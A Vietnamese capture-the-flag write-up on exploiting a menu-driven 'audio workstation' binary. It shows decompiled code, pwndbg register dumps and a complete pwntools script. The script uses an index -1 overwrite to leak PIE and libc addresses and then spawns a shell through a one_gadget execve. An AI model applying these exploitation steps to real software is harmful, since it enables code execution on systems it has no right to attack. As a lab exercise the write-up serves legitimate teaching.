# Audio_Workstation

### Date: 14/12/2026

---

**Challenge**: The studio lights are still on. One more session before dawn.

**Author**: Zac

---

The final one, let's do this.

File tar `audio_workstation.tar` khi `tar -xf` cho ta 3 file: `ld-linux-x86-64.so.2`, `libc.so.6` và `vuln`.

Good god... theo kinh nghiệm của mình thì mấy bài mà cho `libc` riêng sẽ không hề đơn giản chút nào...

Thôi, trước hết ta cứ patch vào trước rồi tính sau, mình sẽ dùng `pwninit` để có được `vuln_patched`.

```sh
pwninit --bin ./vuln --libc ./libc.so.6 --ld ./ld-linux-x86-64.so.2
```

Kế tiếp ta, `chmod` và `checksec`.

```sh
$ chmod 777 ./vuln
$ checksec ./vuln
[*] '/home/redlotus/wannagame/pwn/audio/vuln'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
    Stripped:   No
```

Damn, chỉ có `Stripped` là chưa thôi.

Ok, giờ ta `ida` và xem `main`.

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  int result; // eax
  int v4; // [rsp+4h] [rbp-Ch] BYREF
  unsigned __int64 v5; // [rsp+8h] [rbp-8h]

  v5 = __readfsqword(0x28u);
  snprintf(s: factory_profile, maxlen: 0x20u, format: "Studio Engineer"); <----- // 0: "Studio Engineer" (31 bytes + '\0')
  dword_40E0 = 48000; <--------------------------------------------------------- // 1: 48000 (4 bytes)
  dword_40E4 = 72; <------------------------------------------------------------ // 2: 72 (4 bytes)
  snprintf(s: byte_40E8, maxlen: 0x20u, format: "Nightwave Studio / A-01"); <--- // 3: "Nightwave Studio / A-01" (31 bytes + '\0')
  engine = (__int64)factory_profile; <------------------------------------------ // engine = pointer đến factory_profile
                                                                                 // Để đơn giản, mình sẽ gọi
                                                                                 // engine.ENGINEER, engine.SESSION, engine.MASTER, engine.CONSOLE
  initialize_modules();
  while ( 2 ) // funny
  {
    print_menu();
    if ( (unsigned int)__isoc99_scanf(a1: "%d", &v4) != 1 )
      return 0;
    getchar();
    switch ( v4 )
    {
      // Important part start here
                    |
                    v
      case 1:
        patch_signal_path();
        continue;
      case 2:
        inspect_signal_graph();
        continue;
      case 3:
        edit_console_imprint();
        continue;
      case 4:
        set_master_gain();
        continue;
                    ^
                    |
      // Important part end here

// Bỏ qua các case sau vì không quan trọng
                    |
                    v
      case 5:
        puts(s: "Audio workstation shut down.");
        result = 0;
        break;
      default:
        puts(s: "Unknown command.");
        continue;
    }
    break;
  }
  return result;
}
```

Xem thử cái `initialize_modules` làm gì

```c
unsigned __int64 initialize_modules()
{
  int i; // [rsp+4h] [rbp-Ch]
  unsigned __int64 v2; // [rsp+8h] [rbp-8h]

  v2 = __readfsqword(0x28u);
  for ( i = 0; i <= 5; ++i )
  {
    snprintf(s: (char *)&dsp_modules + 48 * i, maxlen: 0x20u, format: "%s", (&module_names)[i]); <--- // Ok, dsp_modules[6] với mỗi phần tử 48 bytes
                                                                                                      // Trong mỗi phần tử có 1 cái name, 32 bytes
    *((_DWORD *)&unk_4140 + 12 * i) = rates.1[i]; <--- // Một cái word rate, 4 bytes
    *((_DWORD *)&unk_4144 + 12 * i) = blocks.0[i]; <-- // Một cái word block, 4 bytes
    qword_4148[6 * i] = processor_for_module(a1: (unsigned int)(i + 1)); <--- // Và một cái pointer đến function processor_for_module
  }
  return v2 - __readfsqword(0x28u);
}
```

Ta có thể hình dung lại `dsp_modules` như sau:

```c
struct dsp_modules {
  char name[32];
  uint rate;
  uint block;
  void (*callback)(void);
};
```

Xem bên trong `processor_for_module`.

```c
unsigned __int64 (*__fastcall processor_for_module(int a1))()
{
  unsigned __int64 (*result)(); // rax

  switch ( a1 )
  {
    case 1:
      result = (unsigned __int64 (*)())sub_11C9;
      break;
    case 2:
      result = (unsigned __int64 (*)())reverb_process;
      break;
    case 3:
      result = (unsigned __int64 (*)())equalizer_process;
      break;
    case 4:
      result = (unsigned __int64 (*)())limiter_process;
      break;
    case 5:
      result = (unsigned __int64 (*)())echo_process;
      break;
    case 6:
      result = synthesizer_process;
      break;
    default:
      result = nullptr;
      break;
  }
  return result;
}
```

À, vậy nó chỉ đơn giản làm một cái jumper đến function khác cho mỗi `dsp_modules`, và mỗi function nào cũng useless do nó chỉ có `puts` (`sub_11C9` khác biệt vì nó chỉ đến `compressor_process`, và `compressor_process` cũng chỉ `puts` thôi, wow).

Giờ ta check từng `case`, bắt đầu với `case 1`.

```c
unsigned __int64 patch_signal_path()
{
  unsigned int v1; // [rsp+0h] [rbp-10h] BYREF
  int v2; // [rsp+4h] [rbp-Ch] BYREF
  unsigned __int64 v3; // [rsp+8h] [rbp-8h]

  v3 = __readfsqword(0x28u);
  puts(s: "\n=== PATCH BAY ===");
  printf(format: "Output bus (1-5): ");
  fflush(stream: stdout);
  if ( (unsigned int)__isoc99_scanf(a1: "%d", &v1) != 1 ) <-------- // Get int from stdin to v1
    exit(status: 0);
  getchar(); <---------------- // To ignore the '\n' from stdin
  puts(s: "1. Compressor       2. Room Reverb");
  puts(s: "3. Parametric EQ    4. Brickwall Limiter");
  puts(s: "5. Tape Echo        6. FM Synth");
  printf(format: "DSP module: ");
  fflush(stream: stdout);
  if ( (unsigned int)__isoc99_scanf(a1: "%d", &v2) != 1 ) <-------- // Get int from stdin v2
    exit(status: 0);
  getchar(); <---------------- // To ignore the '\n' from stdin
  if ( v1 <= 5 && v2 > 0 && v2 <= 6 ) <------------ // 0 <= v1 <= 5, lạ, tại sao cho phép v1 == 0?
                                                    // 1 <= v2 <= 6
  {
    qword_4088[v1 - 1] = (char *)&dsp_modules + 48 * v2 - 48;
    printf(format: "%s routed to output bus %d.\n", (const char *)&dsp_modules + 48 * v2 - 48, v1);
  }
  else
  {
    puts(s: "Invalid patch assignment.");
  }
  return v3 - __readfsqword(0x28u);
}
```

Có vẻ chưa có gì đặc sắc lắm ngoài việc `qword_4088[v1 - 1]` có thể thành `qword_4088[-1]` (không phải `2^32 - 1` do pointer arithmetic) nếu `v1 == 0`. Nó sẽ viết 8 bytes trước `qword[0]`.

Và `qword_4088` có thể là chứa 5 phần tử do họ cũng có nói `printf(format: "Output bus (1-5): ");`.

Thôi tiếp đến `case 2`.

```c
unsigned __int64 inspect_signal_graph()
{
  int i; // [rsp+Ch] [rbp-14h]
  __int64 v2; // [rsp+10h] [rbp-10h]
  unsigned __int64 v3; // [rsp+18h] [rbp-8h]

  v3 = __readfsqword(0x28u);
  puts(s: "\n=== AUDIO WORKSTATION STATUS ===");
  printf(format: "Engineer: %s\n", (const char *)engine);
  printf(format: "Session rate: %u Hz\n", *(_DWORD *)(engine + 32));
  printf(format: "Master gain: %u dB\n", *(_DWORD *)(engine + 36));
  printf(format: "Console imprint: %s\n", (const char *)(engine + 40));
  puts(s: "\n=== SIGNAL GRAPH ===");
  for ( i = 0; i <= 4; ++i )
  {
    v2 = qword_4088[i];
    if ( v2 != 0 )
    {
      printf(format: "%d. %s\n", i + 1, (const char *)v2);
      printf(format: "   RATE: %u, BLOCK: %u\n", *(_DWORD *)(v2 + 32), *(_DWORD *)(v2 + 36));
      if ( *(_QWORD *)(v2 + 40) != 0 )
        (*(void (**)(void))(v2 + 40))(); <------------ // Cho phép chạy function!!
    }
  }
  putchar(c: 10);
  return v3 - __readfsqword(0x28u);
}
```

!!!

That's the exploit!

Mình có nghịch thử với `case 1` thì điều này xảy ra:

```sh
=== NIGHTWAVE AUDIO WORKSTATION ===
1. Patch DSP module to output bus
2. Inspect signal graph
3. Edit console imprint
4. Set master gain
5. Shutdown workstation
Choice: 1

=== PATCH BAY ===
Output bus (1-5): 1
1. Compressor       2. Room Reverb
3. Parametric EQ    4. Brickwall Limiter
5. Tape Echo        6. FM Synth
DSP module: 3
Parametric EQ routed to output bus 1.

=== NIGHTWAVE AUDIO WORKSTATION ===
1. Patch DSP module to output bus
2. Inspect signal graph
3. Edit console imprint
4. Set master gain
5. Shutdown workstation
Choice: 2

=== AUDIO WORKSTATION STATUS ===
Engineer: Studio Engineer
Session rate: 48000 Hz
Master gain: 72 dB
Console imprint: Nightwave Studio / A-01
                ^
                |
        # Pretty normal

=== SIGNAL GRAPH ===
1. Parametric EQ
   RATE: 96000, BLOCK: 128
[Equalizer] Frequency bands are being shaped.


=== NIGHTWAVE AUDIO WORKSTATION ===
1. Patch DSP module to output bus
2. Inspect signal graph
3. Edit console imprint
4. Set master gain
5. Shutdown workstation
Choice: 1

=== PATCH BAY ===
Output bus (1-5): 0
1. Compressor       2. Room Reverb
3. Parametric EQ    4. Brickwall Limiter
5. Tape Echo        6. FM Synth
DSP module: 3
Parametric EQ routed to output bus 0.

=== NIGHTWAVE AUDIO WORKSTATION ===
1. Patch DSP module to output bus
2. Inspect signal graph
3. Edit console imprint
4. Set master gain
5. Shutdown workstation
Choice: 2

=== AUDIO WORKSTATION STATUS ===
Engineer: Parametric EQ
Session rate: 96000 Hz
Master gain: 128 dB
Console imprint: [��6Y
                ^
                |
             # !!!

=== SIGNAL GRAPH ===
1. Parametric EQ
   RATE: 96000, BLOCK: 128
[Equalizer] Frequency bands are being shaped.
```

Tất cả content trong `engine` bị thay đổi?

Vậy `engine` nằm trước `qword_4088` 8 bytes! Và việc viết vào `qword_4088[-1]` sẽ đè lên `engine`, khiến nó không còn là pointer đến địa chỉ `factory_profile` nữa, mà nó chỉ đến địa chỉ `dsp_modules`.

Cứ xem tiếp với `case 3`.

```c
unsigned __int64 edit_console_imprint()
{
  __int64 v0; // rbx
  unsigned __int64 v2; // [rsp+8h] [rbp-18h]

  v2 = __readfsqword(0x28u);
  puts(s: "\n=== CONSOLE METADATA ===");
  printf(format: "New imprint: ");
  fflush(stream: stdout);
  if ( fgets(s: (char *)(engine + 40), n: 32, stream: stdin) == nullptr ) <------------ // Lấy 32 bytes từ stdin vào engine.CONSOLE
    exit(status: 0);
  v0 = engine;
  *(_BYTE *)(v0 + strcspn(s: (const char *)(engine + 40), reject: "\n") + 40) = 0; <--- // Thêm '\0' vào cuối engine.CONSOLE
  puts(s: "Console imprint updated.");
  return v2 - __readfsqword(0x28u);
}
```

Và vị trí của `engine.CONSOLE` trùng với vị trí của `dsp_modules.callback`, ngon.

Vậy đến với `case` cuối cùng.

```c
unsigned __int64 set_master_gain()
{
  unsigned int v1; // [rsp+4h] [rbp-Ch] BYREF
  unsigned __int64 v2; // [rsp+8h] [rbp-8h]

  v2 = __readfsqword(0x28u);
  printf(format: "Master gain (0-100): ");
  fflush(stream: stdout);
  if ( (unsigned int)__isoc99_scanf(a1: "%u", &v1) != 1 ) <------- // Lấy unsigned int từ stdin vào v1
    exit(status: 0);
  getchar(); <------------------ // Skip '\n' của stdin
  if ( v1 <= 0x64 ) <----------- // 0 <= v1 <= 100
  {
    *(_DWORD *)(engine + 36) = v1; <------ // engine.MASTER = v1
    puts(s: "Master gain updated.");
  }
  else
  {
    puts(s: "Gain out of range.");
  }
  return v2 - __readfsqword(0x28u);
}
```

A big nothing burger.

Ok, vậy ta thấy rõ exploit nằm ở việc cho phép chạy function ở `case 2`.

Với việc `qword_4088[-1]` năm ở vị trí của `engine`, giờ ta chỉ cần dùng random một cái `dsp_modules` nào đó để đè lên, sau đó leak address của `dsp_modules.callback` qua phần `Console imprint:` để lấy được `PIE base`.

Để leak được `libc base` thì là một vấn đề khác... Format string? No... `puts(puts@GOT)`? No... Hmm...

Phần `case 2` chạy function, và các function có thể như các bạn đã (hoặc chưa) biết thì:

```c
f(a,  b,  c,  d,  e,  f)
  ^   ^   ^   ^   ^   ^
  |   |   |   |   |   |
 rdi rsi rdx rcx  r8  r9
```

Giờ ta chưa biết nên để cho nó chạy function gì thì cứ thử check các `rdi`, `rsi`, `rdx`, ... trước khi nó chạy function để xem có được gì không.

```sh
$ pwndbg ./vuln_patched

...

Breakpoint 2, 0x000055555555582e in inspect_signal_graph ()
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
─────────────────────────────────[ REGISTERS / show-flags off / show-compact-regs off ]─────────────────────────────────
*RAX  0x55555555525b (equalizer_process) ◂— endbr64
 RBX  0
*RCX  1
*RDX  0
*RDI  0x7fffffffd330 —▸ 0x7ffff7c61fe0 (funlockfile) ◂— endbr64 <------------------- # wtf
*RSI  0x55555555b2a0 ◂— '   RATE: 96000, BLOCK: 128\nStudio / A-01\n'
*R8   0
*R9   0x7fffffffd765 ◂— 0x960ec3d900383231 /* '128' */
*R10  0
*R11  0x246
 R12  0x7fffffffd9e8 —▸ 0x7fffffffdce4 ◂— '/home/redlotus/wannagame/pwn/audio/vuln_patched'
 R13  0x555555555a9b (main) ◂— endbr64
 R14  0x555555557d70 (__do_global_dtors_aux_fini_array_entry) —▸ 0x555555555190 (__do_global_dtors_aux) ◂— endbr64
 R15  0x7ffff7ffd040 (_rtld_global) —▸ 0x7ffff7ffe2e0 —▸ 0x555555554000 ◂— 0x10102464c457f
*RBP  0x7fffffffd8b0 —▸ 0x7fffffffd8d0 ◂— 1
*RSP  0x7fffffffd890 —▸ 0x7fffffffd9e8 —▸ 0x7fffffffdce4 ◂— '/home/redlotus/wannagame/pwn/audio/vuln_patched'
*RIP  0x55555555582e (inspect_signal_graph+324) ◂— call rax
```

Why tf is `rdi` pointing to stack location that contains pointer to runtime address of `funlockfile`??

![wtf](./wtf.png)

Alrigghhhhtttt!!! Giờ cái `(*(void (**)(void))(v2 + 40))();` nó sẽ chạy function như là `f()`, không hề nhận gì hết, nhưng mà môt function ví dụ như `puts(const char* str)` sẽ nhận, you guessed it, một `string` (là vị trí đầu tiên, nên sẽ lấy từ `rdi`, theo `amd64`) => `puts((char *)RDI);`.

Khi một thằng dev (rõ hơn là Claude hoặc Codex :))) ) viết code và compile thì nếu như code không có cho `puts` ăn gì hết, nó sẽ không compile được. Nhưng khi pwn thì làm gì có chuyện compile ở đây, nó sẽ nhận thẳng `rdi` đang có hiện tại, vì vậy ta có thể leak luôn cái runtime address của `_IO_funlockfile`!

Bài này sẽ sử dùng `ret2libc`, bởi vì `libc` luôn có những function call với shell nên trong `libc` (gần như) luôn luôn có gadget cho ta dùng.

Và để tìm gadget sao cho nó `execve("/bin/sh", NULL, NULL)` thì ta cứ `one_gadget` mà quất.

Khi mình `one_gadget` thì thấy có cái này khả thi

```sh
$ one_gadget libc.so.6

...

0xebbc5 execve("/bin/sh", r10, rdx)
constraints:
  address rbp-0x78 is writable
  [r10] == NULL || r10 == NULL || r10 is a valid argv
  [rdx] == NULL || rdx == NULL || rdx is a valid envp
```
Vậy cần `r10 == rdx == null` và `rbp-0x78 writable`.

Kiểm lại điều kiện trước khi chạy function.

```sh
$ pwndbg ./vuln_patched

...

Breakpoint 2, 0x000055555555582e in inspect_signal_graph ()
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
─────────────────────────────────[ REGISTERS / show-flags off / show-compact-regs off ]─────────────────────────────────
*RAX  0x55555555525b (equalizer_process) ◂— endbr64
 RBX  0
*RCX  1
*RDX  0 <---------------------------------------------------------------- # Ngon
*RDI  0x7fffffffd3d0 —▸ 0x7ffff7c61fe0 (funlockfile) ◂— endbr64
*RSI  0x55555555b2a0 ◂— '   RATE: 96000, BLOCK: 128\nStudio / A-01\n'
*R8   0
*R9   0x7fffffffd805 ◂— 0x74169f8600383231 /* '128' */
*R10  0 <---------------------------------------------------------------- # Ngon
*R11  0x246
 R12  0x7fffffffda88 —▸ 0x7fffffffdd77 ◂— '/home/redlotus/wannagame/vuln_patched'
 R13  0x555555555a9b (main) ◂— endbr64
 R14  0x555555557d70 (__do_global_dtors_aux_fini_array_entry) —▸ 0x555555555190 (__do_global_dtors_aux) ◂— endbr64
 R15  0x7ffff7ffd040 (_rtld_global) —▸ 0x7ffff7ffe2e0 —▸ 0x555555554000 ◂— 0x10102464c457f
*RBP  0x7fffffffd950 —▸ 0x7fffffffd970 ◂— 1
*RSP  0x7fffffffd930 —▸ 0x7fffffffda88 —▸ 0x7fffffffdd77 ◂— '/home/redlotus/wannagame/vuln_patched'
*RIP  0x55555555582e (inspect_signal_graph+324) ◂— call rax

...

pwndbg> p/s  $rbp-0x78
$1 = (void *) 0x7fffffffd878
pwndbg> vmmap 0x7fffffffd878
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
               Start                End Perm     Size  Offset File (set vmmap-prefer-relpaths on)
      0x7ffff7ffe000     0x7ffff7fff000 rw-p     1000       0 [anon_7ffff7ffe]
►     0x7ffffffdd000     0x7ffffffff000 rw-p    22000       0 [stack] +0x20878
                                         ^
                                         |
                                   # Ngon luôn
```

Ok xong bài rồi.

```py
from pwn import *
from pwnlib.gdb import *

e = ELF('./vuln_patched')
libc = ELF('./libc.so.6')
io = process(e.path)

# Lụm cái engine pointer
io.sendline(b'1')
io.sendline(b'0')
io.sendline(b'3') #6

# Lụm luôn cái PIE base
io.sendline(b'2')
io.recvuntil('Console imprint: ')
leaked_address = io.recvn(6) # Do address trong mấy cái 64 bits là 0x00ABCDEF nên ta thấy 6 cái khác 0, rồi để hai cái 0 ở cuối theo lil-edian
pie_base = u64(leaked_address.ljust(8, b'\0')) - e.symbols['equalizer_process']

# Leak the libc base
payload = p64(pie_base + e.plt.puts) # puts thuộc .plt, xem trong ghidra hoặc ida
io.sendline(b'3')
io.sendline(payload)
io.sendline(b'1')
io.sendline(b'1')
io.sendline(b'3')
io.sendline(b'2')
io.recvuntil(b'RATE: 96000, BLOCK: 128\n')
leak_libc = io.recvn(6)
libc_base = u64(leak_libc.ljust(8, b'\0')) - libc.symbols['_IO_funlockfile']

# Letsa go
one_gadget_address = 0xEBBC5
payload = p64(libc_base + one_gadget_address)
io.sendline(b'3')
io.sendline(payload)
io.sendline(b'2')

io.interactive()
```

Và remote thì cứ `io = remote(HOST, PORT)` thôi là xong.

Finally, the flag: `W1{n1ghtw4v3_n3v3r_f4d3s}`

### Note

[`pwninit`](https://github.com/io12/pwninit)

[`one_gadget`](https://github.com/david942j/one_gadget)

Như thường lệ, anh Zac thích để flag.txt sau 2 cái `cd ..`.

### Trivia

Liệu nó có đáng lo ngại khi làm mấy bài pwn mình lại dùng 90% thời gian để nhìn vào `ghidra` hoặc `ida` thay vì `pwndbg`?

Như mình dự đoán, những bài có `libc` riêng là những bài khó nhất. No like khó vcl ra luôn ấy wtf.

À với lại hiện tại cái challenge này đang bị bug hay gì đó, khi remote nếu các bạn dùng `dsp_modules[0]` thì mới chạy được, nhưng các `dsp_modules[1 -> 5]` thì lại bị crash.